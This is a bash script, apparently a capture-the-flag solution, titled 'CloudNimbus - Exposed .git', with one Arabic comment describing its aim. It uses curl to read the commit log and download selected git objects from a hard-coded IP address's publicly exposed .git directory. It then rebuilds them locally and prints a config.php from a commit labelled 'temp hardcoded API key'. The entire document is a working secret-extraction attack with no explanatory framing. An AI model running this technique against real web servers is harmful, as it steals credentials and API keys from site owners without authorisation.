#!/usr/bin/env bash
# CloudNimbus - Exposed .git
# استخراج السرّ من تاريخ المستودع المكشوف دون تنزيل المستودع كاملًا.
set -euo pipefail
BASE="http://18.185.109.103:8302/.git"
WORK="$(mktemp -d)"

echo "[*] reading commit history"
curl -s "$BASE/logs/HEAD"

cd "$WORK"; git init -q .
get() {  # fetch one loose object by full sha
  local o="$1" d=".git/objects/${1:0:2}"
  mkdir -p "$d"
  curl -s "$BASE/objects/${1:0:2}/${1:2}" -o "$d/${1:2}"
}

COMMIT=5aa4f4f28c209009b5e7c144e2d416f1bb08d6ca   # "temp hardcoded API key"
TREE=2c811073770abeb8c49230b03af568a51f3ee28d
BLOB=d71b323bbdeb7ab0e4786b08772a626ccf713756     # config.php

for o in "$COMMIT" "$TREE" "$BLOB"; do get "$o"; done

echo "[*] config.php from the pre-rotation commit:"
git cat-file -p "$BLOB"
